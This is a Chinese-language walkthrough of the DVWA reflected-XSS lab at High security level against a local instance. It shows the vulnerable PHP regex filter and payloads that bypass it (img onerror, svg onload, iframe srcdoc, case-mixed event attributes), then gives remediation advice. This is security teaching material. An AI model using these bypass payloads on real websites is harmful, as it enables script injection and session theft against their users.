# DVWA XSS反射型 High

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_r/
Security Level: high（小皮面板部署）

# 请求

GET 提交，payload 拼在 name 参数里：

```http
GET /dvwa/vulnerabilities/xss_r/?name=<payload> HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=high
```

后端源码（High）：

```php
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t(.*)/i', '', $_GET[ 'name' ] );
echo "<pre>Hello " . $name . "</pre>";
```

升级点：正则 + `/i` 修饰符**不分大小写**删除 `<script>` 标签，`.*` 贪婪匹配连
`<scr<script>ipt>` 这类嵌套双写也整段删掉——Medium 的两条路（大小写、双写）全废。

# Payload
```
<script>alert("这是弹窗")</script>          #发现script被过滤 → 正则整段删除，无弹窗
<img src=1 onerror=alert("绕过")>          #使用img或svg → 正则只认 script 一个标签，img 原样通过，onerror 触发弹窗
<img src=1 o nerror=alert`绕过`>           #可以拆分onerror属性 → 注意：属性名拆成 o 和 nerror 后浏览器按两个无效属性解析，不会触发；事件属性真正可用的是大小写混淆（oNerrOr），本关不过滤事件属性其实无需此招
<iframe srcdoc="<img src=1 onerror=alert('绕过')>">  #利用iframe嵌套 → srcdoc 属性里内嵌一段独立 HTML，img 在框架内执行，payload 同样不含 script 字样
```

# 关键响应
```text
<script>各变体提交  → 无弹窗，回显里 script 标签整段消失（大小写、嵌套双写一律被删）
<img onerror>       → 弹窗"绕过"，页面里 img 渲染成裂图
<svg onload>        → 弹窗"绕过"，页面里 svg 渲染成边框盒子
<iframe srcdoc>     → 弹窗"绕过"，框架内执行
```

# 总结

- High 的正则确实比 str_replace 强：`/i` 堵死大小写，贪婪匹配堵死嵌套双写——但黑名单**只认 script 一个标签**。
- img/svg/iframe 能绕的根源：HTML 里能执行 JS 的标签远不止 `<script>`，凡是有事件属性（onerror、onload）或可内嵌 HTML 的标签都是出口，黑名单永远列不完。
- 事件属性（onerror/onload）本身不分大小写、也不被本关过滤，`<img oNerrOr=...>` 这类混淆写法同样有效。
- 根本问题从头到尾没变：**输出没有做 HTML 编码**。删标签删得再精，也只是在错误的路上走得更快——Impossible 关的 htmlspecialchars 才是根治。

# 修复建议

1. **输出编码（根本修复）**：`htmlspecialchars($name, ENT_QUOTES, 'UTF-8')`，任何标签变纯文本——Impossible 关卡即此做法，外加 Anti-CSRF token。
2. **HttpOnly**：会话 Cookie 加 HttpOnly 属性，`document.cookie` 读不到，XSS 偷不走会话。
3. **CSP**：响应头 `script-src 'self'` 限制脚本来源，内联脚本和内联事件属性都不执行，纵深防御。
4. **输入白名单校验**：name 只允许字母数字，入口先挡掉尖括号和事件属性。
5. **不要用黑名单删标签**：正则写得再精，黑名单思路注定漏（其他标签、srcdoc、data URI……），只能当临时缓解。